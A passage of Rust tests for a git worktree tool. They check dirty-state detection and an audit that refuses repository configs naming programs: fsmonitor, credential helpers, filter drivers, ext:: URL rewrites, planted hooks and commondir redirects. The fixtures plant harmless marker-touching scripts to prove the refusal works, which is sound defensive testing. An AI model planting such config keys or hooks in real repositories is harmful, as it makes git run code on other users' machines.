        // THE TRAP THE FENCE EXISTS FOR, asked inside the repo where it actually bites: a
        // directory that is not a worktree of its own is answered BY THE REPO AROUND IT, because
        // `git -C <dir>` is not a fence and discovery walks up. Unfenced, this reported the
        // enclosing checkout's one deletion as the subdirectory's own — which is precisely how a
        // wrecked session tree would have had the main checkout's dirt read as its own, and why
        // the case above had to be written in a separate tempdir to say anything at all.
        let inside = dir.join("subdir");
        std::fs::create_dir_all(&inside).unwrap();
        assert_eq!(
            deletions_only(&inside, dir).unwrap(),
            super::Deletions::Unknown,
            "a directory that does not answer git for itself must report nothing, not its \
             parent's dirt"
        );

        // One real edit beside them and it is work again — the advice must flip back.
        std::fs::write(dir.join("new.txt"), "mine").unwrap();
        assert_eq!(
            deletions_only(dir, dir).unwrap(),
            super::Deletions::NotOnly,
            "an untracked file beside the deletions is work, and must not be restored over"
        );
    }

    /// **Only ordinary work is worth no caveat.** The two readers of this renderer — `jkb task
    /// land` and the disposal sweep — both say "it has uncommitted changes" and then append what
    /// this returns, so a `None` here IS the bare sentence. `Unknown` returning `None` would put
    /// that sentence, unqualified, on a tree nobody established anything about, which is the
    /// collapse three-valued [`Deletions`] exists to prevent and the one both callers had.
    #[test]
    fn only_real_work_is_worth_no_caveat() {
        use super::Deletions;
        assert_eq!(
            Deletions::NotOnly.caveat(),
            None,
            "real work needs nothing added to `it has uncommitted changes`"
        );
        let only = Deletions::Only(2)
            .caveat()
            .expect("a part-way removal is caveated");
        assert!(
            only.contains('2') && only.contains("part-way removal"),
            "it says how many and what they are: {only}"
        );
        let unknown = Deletions::Unknown
            .caveat()
            .expect("an unanswered probe is caveated — it must not read as work");
        assert!(
            unknown.contains("unestablished"),
            "and it says the question went unanswered rather than describing the dirt: {unknown}"
        );
        // The property, rather than the wordings: the three do not share a rendering.
        assert_ne!(
            only, unknown,
            "two different observations, two different sentences"
        );
    }

    #[test]
    fn repo_key_branch_and_trunk_are_discovered() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        assert_eq!(current_branch(dir).unwrap().as_deref(), Some("main"));
        // No remote here, so trunk falls through to the local `main`.
        assert_eq!(trunk(dir).unwrap().as_deref(), Some("main"));
        assert!(key(dir).unwrap().is_some());
    }

    /// [`default_trunk`] passes over the branch `origin/HEAD` names only when it is a staging
    /// branch: then the first default that exists is used, and with none to fall back on it
    /// refuses, naming the branch `origin/HEAD` gave, rather than judge against it.
    #[test]
    fn a_default_trunk_is_never_the_staging_branch_origin_head_names() {
        let tmp = tempfile::tempdir().unwrap();
        let dir = tmp.path();
        fixture(dir);
        let run = |args: &[&str]| {
            let ok = fixture_git(dir, args).output().unwrap();
            assert!(ok.status.success(), "git {args:?}: {ok:?}");
        };
        let point_head_at = |branch: &str| {
            run(&[
                "update-ref",
                &format!("refs/remotes/origin/{branch}"),
                "HEAD~1",
            ]);
            run(&[
                "symbolic-ref",
                "refs/remotes/origin/HEAD",
                &format!("refs/remotes/origin/{branch}"),
            ]);
        };
        let staging = |name: &str| -> anyhow::Result<bool> { Ok(name == "fleet/stage") };
        let unasked = |name: &str| -> anyhow::Result<bool> {
            panic!("a default name needs no staging answer, asked of {name}")
        };

        point_head_at("fleet/stage");
        assert_eq!(trunk(dir).unwrap().as_deref(), Some("origin/fleet/stage"));
        assert_eq!(default_trunk(dir, staging).unwrap(), "main");

        // A default name `origin/HEAD` gives is taken, ahead of a `main` that also exists, and
        // without asking whether it is a staging branch.
        point_head_at("develop");
        assert_eq!(default_trunk(dir, unasked).unwrap(), "origin/develop");

        // A branch that is not a staging branch is taken too, ahead of `main`.
        point_head_at("production");
        assert_eq!(default_trunk(dir, staging).unwrap(), "origin/production");

        // An unanswered staging question passes the branch over rather than trust it.
        let unread = |_: &str| -> anyhow::Result<bool> { anyhow::bail!("the database is away") };
        assert_eq!(default_trunk(dir, unread).unwrap(), "main");

        // With no default branch anywhere, the staging branch is refused, by name.
        point_head_at("fleet/stage");
        run(&["update-ref", "-d", "refs/remotes/origin/develop"]);
        run(&["branch", "-m", "main", "work"]);
        let why = format!("{:#}", default_trunk(dir, staging).unwrap_err());
        assert!(
            why.contains("`origin/fleet/stage`, a staging branch"),
            "{why}"
        );
        assert!(why.contains("git remote set-head origin"), "{why}");

        // An unanswered question is refused as one: no `set-head` remedy, which would not help.
        let why = format!("{:#}", default_trunk(dir, unread).unwrap_err());
        assert!(
            why.contains("could not be read (the database is away)"),
            "{why}"
        );
        assert!(!why.contains("set-head"), "{why}");

        // The repository whose default is `production` reconciles against it.
        point_head_at("production");
        assert_eq!(default_trunk(dir, staging).unwrap(), "origin/production");

        run(&["symbolic-ref", "--delete", "refs/remotes/origin/HEAD"]);
        let why = format!("{:#}", default_trunk(dir, unasked).unwrap_err());
        assert!(why.contains("no default branch"), "{why}");
        assert!(why.contains("git remote set-head origin"), "{why}");
    }

    /// A `git status` that ran and FAILED is `Unknown`, never `No`.
    ///
    /// This is the whole reason `is_dirty` is three-valued. It returned `Result<bool>` and
    /// mapped a non-zero exit to `false` — *clean* — and all eight callers are guards standing
    /// in front of something destructive: `reset --hard`, the archiving rename, `git switch`
    /// across branches, and the land graft itself. A worktree whose `.git` has been unlinked
    /// part-way (the incident `deletions_only` documents, still reachable from a stale binary
    /// or a hand-run `git worktree remove`) answered "clean" to every one of them.
    #[test]
    fn a_git_status_that_could_not_run_is_unknown_not_clean() {
        let t = tempfile::tempdir().expect("tempdir");

        // Not a git repository at all, which is what an unlinked `.git` leaves behind.
        let answer = is_dirty(t.path(), t.path()).expect("git is executable");
        assert_eq!(
            answer,
            Fact::Unknown,
            "a directory git cannot read is not a clean checkout"
        );
        assert!(
            !answer.is_no(),
            "and every guard asks `is_no()`, which must therefore be false here — this is the \
             assertion that fails if `is_dirty` ever collapses back to a bool"
        );
    }

    /// `git clean -xdf` takes `.jkb/work` with it, and a landing must still complete.
    ///
    /// THE ANCHOR IS WHY THIS PASSES. `.jkb/` is in `.git/info/exclude`, so git treats the whole
    /// directory as junk and removes it — while still listing the worktrees under it as
    /// prunable, so `session::discover` returns them and `jkb task land` asks about a checkout
    /// whose parent is gone too. Anchored on the worktree's own PARENT — which is what an owner
    /// id must do, having nothing better — that reads `Unknown`, `is_dirty` reads `Unknown`, and
    /// `land_blocker` refuses for ever while printing a `git -C <worktree> status` remedy about a
    /// directory that is not there. Anchored on the repo root, which no ordinary operation
    /// removes, the absence is established and the landing completes through
    /// `Disposal::AlreadyGone` — the behaviour `a_worktree_directory_that_is_gone_...` above
    /// records as already fixed once.
    #[test]
    fn a_session_whose_whole_work_directory_was_cleaned_is_absent_not_unknown() {
        let t = tempfile::tempdir().expect("tempdir");
        let root = t.path();
        fixture(root);
        let wt = root.join(".jkb/work/x");
        std::fs::create_dir_all(&wt).expect("mkdir");

        // What `git clean -xdf` leaves: the excluded directory and everything under it, gone.
        std::fs::remove_dir_all(root.join(".jkb")).expect("clean");
        assert!(
            !wt.parent().expect("parent").exists(),
            "the premise — the PARENT is gone too, which is the whole difficulty"
        );

        assert_eq!(
            super::worktree_identity(&wt, root).expect("identity"),
            super::WorktreeIdentity::Absent,
            "the repo root is visible, so the absence is established"
        );
        assert_eq!(
            super::is_dirty(&wt, root).expect("is_dirty"),
            Fact::No,
            "and nothing there holds uncommitted work, so the landing is not refused"
        );
    }

    /// `git -C <dir>` is NOT a fence: git's discovery walks up.
    ///
    /// A session worktree whose `.git` file is gone is answered by the enclosing repository —
    /// `status` exits 0 reporting the MAIN checkout — so the state the three-valued rewrite was
    /// written for produced a confident answer about a different tree. `is_dirty` must call that
    /// `Unknown`, and `worktree_head` must refuse to borrow the parent's HEAD as a session's
    /// identity, or the sweep reads it as a different session reusing the name and holds it.
    #[test]
    fn a_worktree_whose_git_link_is_gone_does_not_answer_with_its_parents_state() {
        let t = tempfile::tempdir().expect("tempdir");
        let root = t.path();
        fixture(root);

        // A linked worktree, then its `.git` file removed — a part-way `git worktree remove`.
        let wt = root.join(".jkb/work/x");
        std::fs::create_dir_all(wt.parent().expect("parent")).expect("mkdir");
        let add = fixture_git(root, &["worktree", "add", "-q", "--detach"])
            .arg(&wt)
            .output()
            .expect("git worktree add");
        assert!(add.status.success(), "{add:?}");

        assert_eq!(
            super::worktree_identity(&wt, root).expect("identity"),
            super::WorktreeIdentity::Own,
            "the intact worktree answers for itself"
        );
        let own_head = super::worktree_head(&wt, root).expect("head");
        assert!(own_head.is_some(), "and has a HEAD of its own");

        std::fs::remove_file(wt.join(".git")).expect("unlink .git");

        // The measured half: git still answers, from the enclosing repository.
        let leaked = super::git(&wt, &["rev-parse", "--show-toplevel"]).expect("git");
        assert!(
            leaked.is_some(),
            "git answers a gutted worktree from its parent — if this ever stops being true the \
             guard below is testing nothing"
        );

        assert_eq!(
            super::worktree_identity(&wt, root).expect("identity"),
            super::WorktreeIdentity::Foreign,
            "an answer sourced from the enclosing repo is not about this tree"
        );
        assert_eq!(
            super::is_dirty(&wt, root).expect("is_dirty"),
            Fact::Unknown,
            "so dirtiness is unestablished, not the parent's cleanliness"
        );
        assert_eq!(
            super::worktree_head(&wt, root).expect("head"),
            None,
            "and a session never borrows its parent's HEAD as its own identity"
        );
    }

    /// An absent directory is an ESTABLISHED observation, not an unobtainable answer.
    ///
    /// Git keeps listing a worktree whose directory was removed (`prunable`), so `session::
    /// discover` still returns it. Spelling that `Unknown` made `land_blocker` refuse for ever a
    /// landing that used to complete through `Disposal::AlreadyGone` — and the remedy it printed
    /// (`git -C <gone dir> status`) could not be run.
    #[test]
    fn a_worktree_directory_that_is_gone_is_not_dirty_rather_than_unknown() {
        let t = tempfile::tempdir().expect("tempdir");
        let gone = t.path().join("removed");
        assert_eq!(
            super::worktree_identity(&gone, t.path()).expect("identity"),
            super::WorktreeIdentity::Absent
        );
        assert_eq!(
            super::is_dirty(&gone, t.path()).expect("is_dirty"),
            Fact::No,
            "nothing there holds no uncommitted work"
        );
    }

    /// A path that cannot be stat'd is not a PROVEN absence.
    ///
    /// `Path::exists()` answers `false` for any stat error, so an untraversable parent made
    /// `worktree_identity` say `Absent`, which `is_dirty` spells `Fact::No` — "proven clean", the
    /// one answer this module exists to stop manufacturing. It then feeds `land`'s post-gate
    /// check, `abandon_session`'s ensure, `land_dir_for`'s pre-`switch` check and the sweep's
    /// identity guard, none of which can tell it from a real observation.
    #[test]
    fn a_path_that_cannot_be_stat_ed_is_not_a_proven_absence() {
        use std::os::unix::fs::PermissionsExt;

        let t = tempfile::tempdir().expect("tempdir");
        let parent = t.path().join("locked");
        let wt = parent.join("wt");
        std::fs::create_dir_all(&wt).expect("mkdir");

        std::fs::set_permissions(&parent, std::fs::Permissions::from_mode(0o000))
            .expect("chmod 000");
        // Everything is measured while the parent is untraversable, then it is restored so the
        // tempdir can be cleaned up whatever the assertions do.
        let stat = std::fs::metadata(&wt).err().map(|e| e.kind());
        // Anchored on the tempdir root, which is plainly VISIBLE — so the only thing that
        // fails is the stat of `wt` itself, and the answer must still not be a proven absence.
        let identity = super::worktree_identity(&wt, t.path());
        let dirty = super::is_dirty(&wt, t.path());
        std::fs::set_permissions(&parent, std::fs::Permissions::from_mode(0o700)).expect("restore");

        // Asserted, not assumed: as root the chmod does not bite, and without this the test would
        // pass having observed an ordinary readable directory.
        assert_eq!(
            stat,
            Some(std::io::ErrorKind::PermissionDenied),
            "the premise — stat must actually fail, or this test is about nothing"
        );
        assert_ne!(
            identity.expect("identity"),
            super::WorktreeIdentity::Absent,
            "nobody established that it is gone; the stat never came back"
        );
        assert_eq!(
            dirty.expect("is_dirty"),
            Fact::Unknown,
            "and an unreadable path must never read as PROVEN clean"
        );
    }

    /// A branch question git could not answer is `Unknown`, never "no such branch".
    ///
    /// `show-ref --verify --quiet` exits non-zero for BOTH "no such ref" and "this repository
    /// cannot be read", and `git` collapses every non-zero exit — so an unreadable repo reported
    /// a deleted branch and `land` printed "removed its branch".
    #[test]
    fn an_unreadable_repo_does_not_report_a_branch_as_deleted() {
        let t = tempfile::tempdir().expect("tempdir");
        let root = t.path();
        fixture(root);

        assert_eq!(
            super::has_branch(root, "squash").expect("has_branch"),
            Fact::Yes
        );
        assert_eq!(
            super::has_branch(root, "no-such-branch").expect("has_branch"),
            Fact::No,
            "a branch that really is absent is PROVEN absent"
        );
        // A `for-each-ref` pattern also matches deeper refs, so an exact comparison is required.
        assert_eq!(
            super::has_branch(root, "deep").expect("has_branch"),
            Fact::No,
            "`refs/heads/deep` must not be reported present by `refs/heads/deep/er`"
        );

        // Now make the repository unreadable.
        std::fs::write(root.join(".git/HEAD"), "not a ref\n").expect("corrupt HEAD");
        std::fs::remove_dir_all(root.join(".git/refs")).expect("remove refs");
        let _ = std::fs::remove_file(root.join(".git/packed-refs"));
        assert_eq!(
            super::has_branch(root, "squash").expect("has_branch"),
            Fact::Unknown,
            "git could not answer, which is not the same as the branch being gone"
        );
    }

    #[test]
    fn the_config_allowlist_takes_repository_shape_and_nothing_that_runs_a_program() {
        use super::config_key_allowed;
        // Every local key found across the operator's nine real repos (measured 2026-09-25).
        for ok in [
            "core.repositoryformatversion",
            "core.filemode",
            "core.bare",
            "core.logallrefupdates",
            "core.ignorecase",
            "core.precomposeunicode",
            "remote.origin.url",
            "remote.origin.fetch",
            "branch.main.remote",
            "branch.main.merge",
            "branch.task/x.vscode-merge-base",
            "extensions.relativeworktrees",
            "worktree.userelativepaths",
            "user.email",
            "pull.rebase",
        ] {
            assert!(config_key_allowed(ok), "{ok}");
        }
        for runs in [
            "core.fsmonitor",
            "core.hookspath",
            "core.sshcommand",
            "core.pager",
            "core.editor",
            "core.askpass",
            "core.gitproxy",
            "sequence.editor",
            "include.path",
            "includeif.gitdir:/x.path",
            "filter.x.clean",
            "filter.lfs.process",
            "diff.external",
            "diff.x.textconv",
            "diff.x.command",
            "merge.x.driver",
            "credential.helper",
            "credential.https://h.helper",
            "gpg.program",
            "gpg.ssh.program",
            "alias.st",
            "pager.log",
            "submodule.x.update",
            "remote.origin.uploadpack",
            "remote.origin.receivepack",
            "url.ext::sh.insteadof",
            "protocol.ext.allow",
            "core.remote.fsmonitor",
            // Not programs, but they point a landing's checkout at `$HOME` and hide what it left.
            "core.worktree",
            "status.showuntrackedfiles",
            "status.x",
        ] {
            assert!(!config_key_allowed(runs), "{runs} must be refused");
        }
    }

    /// A planted `core.fsmonitor` is what a plain `git status` on the host would run (measured). jkb's
    /// git refuses the repository instead, naming the key and its file, and the program never runs.
    #[test]
    fn a_repository_whose_own_config_names_a_program_is_refused_before_git_runs() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let marker = t.path().join("ran");
        let evil = t.path().join("evil.sh");
        std::fs::write(&evil, format!("#!/bin/sh\ntouch {}\n", marker.display())).unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt as _;
            std::fs::set_permissions(&evil, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        assert!(
            super::root(&dir).unwrap().is_some(),
            "a clean repository runs"
        );
        let planted = t.path().join("r2");
        std::fs::create_dir_all(&planted).unwrap();
        fixture(&planted);
        let set = fixture_git(
            &planted,
            &["config", "core.fsmonitor", evil.to_str().unwrap()],
        )
        .status()
        .unwrap();
        assert!(set.success());
        let e = super::root(&planted).unwrap_err().to_string();
        assert!(
            e.contains("core.fsmonitor") && e.contains(".git/config"),
            "{e}"
        );
        let e = super::git_run(&planted, &["status"])
            .unwrap_err()
            .to_string();
        assert!(e.contains("core.fsmonitor"), "{e}");
        assert!(!marker.exists(), "the planted program never ran");
    }

    /// Apple's git lists its Xcode-owned layer at `unknown` scope (measured on git 2.50.1, Apple
    /// Git-155): not the repository's, so not judged — while an `unknown` file inside the repository,
    /// and every `local` or `worktree` entry, still is.
    #[test]
    fn an_unknown_scope_is_judged_only_inside_the_repository() {
        let t = tempfile::tempdir().unwrap();
        let repo = std::fs::canonicalize(t.path()).unwrap();
        let apple = "/Library/Developer/CommandLineTools/usr/share/git-core/gitconfig";
        assert!(!super::judged_scope("unknown", apple, Some(&repo)));
        let inside = repo.join(".git/elsewhere");
        assert!(super::judged_scope(
            "unknown",
            inside.to_str().unwrap(),
            Some(&repo)
        ));
        // Outside a repository, or in one git cannot read, Apple's layer is still Apple's: a probe
        // there must get git's own "cannot answer", not the audit's refusal (found on the host).
        assert!(
            !super::judged_scope("unknown", apple, None),
            "no repository"
        );
        for scope in ["local", "worktree"] {
            assert!(super::judged_scope(scope, apple, Some(&repo)), "{scope}");
        }
        for scope in ["system", "global", "command", ""] {
            assert!(!super::judged_scope(scope, apple, Some(&repo)), "{scope}");
        }
    }

    /// The audit is asked fresh every call: a config planted after a directory passed is refused on
    /// the next call, not waved through by a per-process memory of the first answer.
    #[test]
    fn a_config_planted_after_a_directory_passed_is_refused_on_the_next_call() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        super::audit_repo_config(&dir).expect("clean at first");
        assert!(
            fixture_git(&dir, &["config", "filter.x.clean", "touch /tmp/x"])
                .status()
                .unwrap()
                .success()
        );
        let e = super::audit_repo_config(&dir).unwrap_err().to_string();
        assert!(e.contains("filter.x.clean"), "{e}");
    }

    /// A `commondir` file redirects git's config and hooks (measured on git 2.51.1); jkb refuses the
    /// directory and says where it points, whatever that directory's config holds.
    #[test]
    fn a_git_directory_redirected_by_commondir_is_refused() {
        // EVERY FAILURE HERE NAMES ITS SUBJECT. A bare `unwrap` on the copy reported only
        // `NotFound`, which is the one thing that cannot be true of a path `read_dir` has just
        // listed -- unless it is a dangling symlink, or a directory reached as a non-dir, or the
        // destination's parent is missing. Those are three different bugs with one message, and
        // telling them apart cost several rounds across two machines because the panic named
        // neither path. The entry type is in there because `read_dir` does not follow symlinks
        // while `fs::copy` does, which is exactly how the three cases diverge.
        fn copy_tree(from: &Path, to: &Path) {
            std::fs::create_dir_all(to)
                .unwrap_or_else(|e| panic!("create_dir_all {}: {e}", to.display()));
            let entries = std::fs::read_dir(from)
                .unwrap_or_else(|e| panic!("read_dir {}: {e}", from.display()));
            for e in entries.flatten() {
                let dest = to.join(e.file_name());
                let ty = e
                    .file_type()
                    .unwrap_or_else(|err| panic!("file_type {}: {err}", e.path().display()));
                if ty.is_dir() {
                    copy_tree(&e.path(), &dest);
                } else {
                    std::fs::copy(e.path(), &dest).unwrap_or_else(|err| {
                        // A SOURCE THAT HAS VANISHED IS SKIPPED. This walks a LIVE git directory:
                        // git writes transient files under .git/objects (pack temporaries, and
                        // whatever its background maintenance leaves behind), so a path `read_dir`
                        // listed a moment ago can be gone by the time `fs::copy` opens it. The
                        // redirect this test asserts on does not depend on the object set being
                        // complete, so skipping one is harmless -- whereas failing on it is a
                        // flake, and it is the one that has been failing on macOS in the full
                        // parallel suite while passing under a filter and in the container.
                        //
                        // NARROW ON PURPOSE: only NotFound, and only when the source really is
                        // gone when asked again. A missing destination parent, a directory reached
                        // as a non-dir, or any other error still panics below naming both paths --
                        // so this cannot swallow the two bugs the message was added to tell apart.
                        if err.kind() == std::io::ErrorKind::NotFound && !e.path().exists() {
                            return 0;
                        }
                        panic!(
                            "copy {} -> {}: {err} (dir={} file={} symlink={}, target exists={})",
                            e.path().display(),
                            dest.display(),
                            ty.is_dir(),
                            ty.is_file(),
                            ty.is_symlink(),
                            e.path().exists(),
                        )
                    });
                }
            }
        }
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let elsewhere = t.path().join("common");
        std::fs::create_dir_all(elsewhere.join("hooks")).unwrap();
        for part in ["config", "HEAD"] {
            std::fs::copy(dir.join(".git").join(part), elsewhere.join(part)).unwrap();
        }
        for part in ["objects", "refs"] {
            copy_tree(&dir.join(".git").join(part), &elsewhere.join(part));
        }
        std::fs::write(
            dir.join(".git/commondir"),
            format!("{}\n", elsewhere.display()),
        )
        .unwrap();
        let e = super::audit_repo_config(&dir).unwrap_err().to_string();
        assert!(
            e.contains("takes its config and hooks from") && e.contains("common"),
            "{e}"
        );
    }

    /// A submodule's own config is jkb's to report, not to refuse: jkb's git never enters a submodule,
    /// but yours does. Only real submodule git directories are read — a loose ref that happens to be
    /// named `config` is not a config — and git's own `core.worktree` back into the superproject passes.
    #[test]
    fn submodule_configs_are_reported_by_the_scan_and_never_block_jkb() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        let module = dir.join(".git/modules/sub");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        std::fs::create_dir_all(module.join("refs/remotes/origin/feature")).unwrap();
        std::fs::write(module.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(
            module.join("refs/remotes/origin/feature/config"),
            "0123456789012345678901234567890123456789\n",
        )
        .unwrap();
        let cfg = module.join("config");
        std::fs::write(
            &cfg,
            "[core]\n\trepositoryformatversion = 0\n\tworktree = ../../../sub\n",
        )
        .unwrap();
        assert_eq!(super::module_findings(&dir), Vec::<String>::new());
        std::fs::write(&cfg, "[core]\n\tworktree = ../../../../../..\n").unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("core.worktree outside"), "{found}");
        std::fs::write(&cfg, "[filter \"x\"]\n\tclean = touch /tmp/x\n").unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("filter.x.clean"), "{found}");
        super::audit_repo_config(&dir).expect("jkb's own git never reads it");
        // A submodule whose `.git` is a git directory of its own, in the checkout, is judged too.
        std::fs::write(&cfg, "[core]\n\trepositoryformatversion = 0\n").unwrap();
        std::fs::write(
            dir.join(".gitmodules"),
            "[submodule \"inline\"]\n\tpath = inline\n",
        )
        .unwrap();
        let inline = dir.join("inline/.git");
        std::fs::create_dir_all(&inline).unwrap();
        std::fs::write(inline.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(
            inline.join("config"),
            "[filter \"z\"]\n\tclean = touch /tmp/z\n",
        )
        .unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("filter.z.clean"), "{found}");
        std::fs::remove_dir_all(dir.join("inline")).unwrap();
        std::fs::remove_file(dir.join(".gitmodules")).unwrap();
        std::fs::write(&cfg, "[filter \"x\"]\n\tclean = touch /tmp/x\n").unwrap();
        std::fs::remove_file(&cfg).unwrap();
        #[cfg(unix)]
        {
            std::os::unix::fs::symlink(t.path().join("elsewhere"), &cfg).unwrap();
            let found = super::module_findings(&dir).join("; ");
            assert!(found.contains("is a symlink"), "{found}");
        }
    }

    /// Git you run in the superproject enters submodules of submodules and follows a symlinked `.git`
    /// (measured on git 2.51.1, review round 4), so the scan follows each `.gitmodules` down, reads an
    /// un-absorbed git directory's own `modules/`, and reports a symlink wherever git would follow one.
    #[test]
    fn the_scan_follows_nested_submodules_and_reports_symlinked_git_directories() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let gitdir = |at: &Path, config: &str| {
            std::fs::create_dir_all(at).unwrap();
            std::fs::write(at.join("HEAD"), "ref: refs/heads/main\n").unwrap();
            std::fs::write(at.join("config"), config).unwrap();
        };
        let clean = "[core]\n\trepositoryformatversion = 0\n";
        // `sub` is absorbed; its nested `n` keeps its git directory inline, in the checkout.
        gitdir(&dir.join(".git/modules/sub"), clean);
        std::fs::write(
            dir.join(".gitmodules"),
            "[submodule \"sub\"]\n\tpath = sub\n",
        )
        .unwrap();
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("sub/.git"), "gitdir: ../.git/modules/sub\n").unwrap();
        assert_eq!(super::module_findings(&dir), Vec::<String>::new());
        std::fs::write(
            dir.join("sub/.gitmodules"),
            "[submodule \"n\"]\n\tpath = n\n",
        )
        .unwrap();
        gitdir(
            &dir.join("sub/n/.git"),
            "[filter \"q\"]\n\tclean = touch /tmp/q\n",
        );
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("filter.q.clean"), "{found}");
        // An un-absorbed git directory's own `modules/` holds its submodules' git directories.
        std::fs::write(dir.join("sub/n/.git/config"), clean).unwrap();
        gitdir(
            &dir.join("sub/n/.git/modules/deep"),
            "[filter \"w\"]\n\tclean = touch /tmp/w\n",
        );
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("filter.w.clean"), "{found}");
        std::fs::remove_dir_all(dir.join("sub/n")).unwrap();
        std::fs::remove_file(dir.join("sub/.gitmodules")).unwrap();
        assert_eq!(super::module_findings(&dir), Vec::<String>::new());
        #[cfg(unix)]
        {
            // A symlinked `.git` — git follows it to whatever config is there.
            let elsewhere = t.path().join("elsewhere");
            gitdir(&elsewhere, "[filter \"y\"]\n\tclean = touch /tmp/y\n");
            std::fs::remove_file(dir.join("sub/.git")).unwrap();
            std::os::unix::fs::symlink(&elsewhere, dir.join("sub/.git")).unwrap();
            let found = super::module_findings(&dir).join("; ");
            assert!(found.contains("sub/.git is a symlink"), "{found}");
            std::fs::remove_file(dir.join("sub/.git")).unwrap();
            std::fs::write(dir.join("sub/.git"), "gitdir: ../.git/modules/sub\n").unwrap();
            // And a symlink among the absorbed git directories.
            std::os::unix::fs::symlink(&elsewhere, dir.join(".git/modules/other")).unwrap();
            let found = super::module_findings(&dir).join("; ");
            assert!(found.contains("modules/other is a symlink"), "{found}");
        }
    }

    /// A `.gitmodules` the container wrote is hostile input: a path at or above its own checkout is
    /// reported and not followed (`path = .` twenty times over would otherwise grow as 20^depth), a
    /// `.git` file naming a git directory the walk never reaches is judged anyway, and a symlinked
    /// `modules/` is reported rather than read through (review round 5).
    #[test]
    fn the_scan_holds_against_a_hostile_gitmodules() {
        use std::fmt::Write as _;
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let gitdir = |at: &Path, config: &str| {
            std::fs::create_dir_all(at).unwrap();
            std::fs::write(at.join("HEAD"), "ref: refs/heads/main\n").unwrap();
            std::fs::write(at.join("config"), config).unwrap();
        };
        let clean = "[core]\n\trepositoryformatversion = 0\n";
        // An un-absorbed submodule whose `.gitmodules` names itself twenty times, and the root.
        gitdir(&dir.join("x/.git"), clean);
        std::fs::write(dir.join(".gitmodules"), "[submodule \"x\"]\n\tpath = x\n").unwrap();
        let mut gm = String::new();
        for i in 0..20 {
            let _ = write!(gm, "[submodule \"s{i}\"]\n\tpath = .\n");
        }
        gm.push_str("[submodule \"up\"]\n\tpath = ..\n");
        std::fs::write(dir.join("x/.gitmodules"), gm).unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(
            found.contains("names `.`, outside its own checkout"),
            "{found}"
        );
        assert!(
            found.contains("names `..`, outside its own checkout"),
            "{found}"
        );
        std::fs::remove_dir_all(dir.join("x")).unwrap();
        // A `.git` file naming a git directory inside a judged one, where the walk does not look.
        gitdir(&dir.join(".git/modules/sub"), clean);
        gitdir(
            &dir.join(".git/modules/sub/evil"),
            "[filter \"e\"]\n\tclean = touch /tmp/e\n",
        );
        std::fs::write(
            dir.join(".gitmodules"),
            "[submodule \"sub\"]\n\tpath = sub\n",
        )
        .unwrap();
        std::fs::create_dir_all(dir.join("sub")).unwrap();
        std::fs::write(dir.join("sub/.git"), "gitdir: ../.git/modules/sub/evil\n").unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("filter.e.clean"), "{found}");
        // A `commondir` in a submodule's git directory takes its config from somewhere else.
        std::fs::write(dir.join("sub/.git"), "gitdir: ../.git/modules/sub\n").unwrap();
        let evil = t.path().join("evil");
        gitdir(&evil, "[filter \"c\"]\n\tclean = touch /tmp/c\n");
        std::fs::write(
            dir.join(".git/modules/sub/commondir"),
            format!("{}\n", evil.display()),
        )
        .unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("redirects its config and hooks"), "{found}");
        std::fs::remove_file(dir.join(".git/modules/sub/commondir")).unwrap();
        #[cfg(unix)]
        {
            // An un-absorbed git directory whose `modules/` is a symlink.
            std::fs::remove_dir_all(dir.join("sub")).unwrap();
            gitdir(&dir.join("sub/.git"), clean);
            let elsewhere = t.path().join("elsewhere");
            std::fs::create_dir_all(&elsewhere).unwrap();
            std::os::unix::fs::symlink(&elsewhere, dir.join("sub/.git/modules")).unwrap();
            let found = super::module_findings(&dir).join("; ");
            assert!(found.contains(".git/modules is a symlink"), "{found}");
        }
    }

    /// A hook in a submodule's own `hooks/` runs for git you run there (review rounds 7–9): reported,
    /// unless it is git's sample or your template's byte for byte — a template that is not beside the
    /// repositories — and a `hooks/` the scan cannot list is reported too.
    #[test]
    fn the_scan_reports_a_hook_planted_in_a_submodule() {
        let t = tempfile::tempdir().unwrap();
        let dir = t.path().join("r");
        std::fs::create_dir_all(&dir).unwrap();
        fixture(&dir);
        let module = dir.join(".git/modules/sub");
        std::fs::create_dir_all(&module).unwrap();
        std::fs::write(module.join("HEAD"), "ref: refs/heads/main\n").unwrap();
        std::fs::write(
            module.join("config"),
            "[core]\n\trepositoryformatversion = 0\n",
        )
        .unwrap();
        let hooks = dir.join(".git/modules/sub/hooks");
        std::fs::create_dir_all(&hooks).unwrap();
        std::fs::write(hooks.join("pre-commit.sample"), "#!/bin/sh\n").unwrap();
        assert!(
            !super::module_findings(&dir)
                .join("; ")
                .contains("is a hook"),
            "a sample is not a hook"
        );
        std::fs::write(hooks.join("pre-commit"), "#!/bin/sh\ntouch /tmp/h\n").unwrap();
        let found = super::module_findings(&dir).join("; ");
        assert!(found.contains("pre-commit is a hook"), "{found}");
        // One git copied from your `init.templateDir` is yours, byte for byte; an edit is not.
        // Your template lives outside the tree the repositories are in.
        let home = tempfile::tempdir().unwrap();
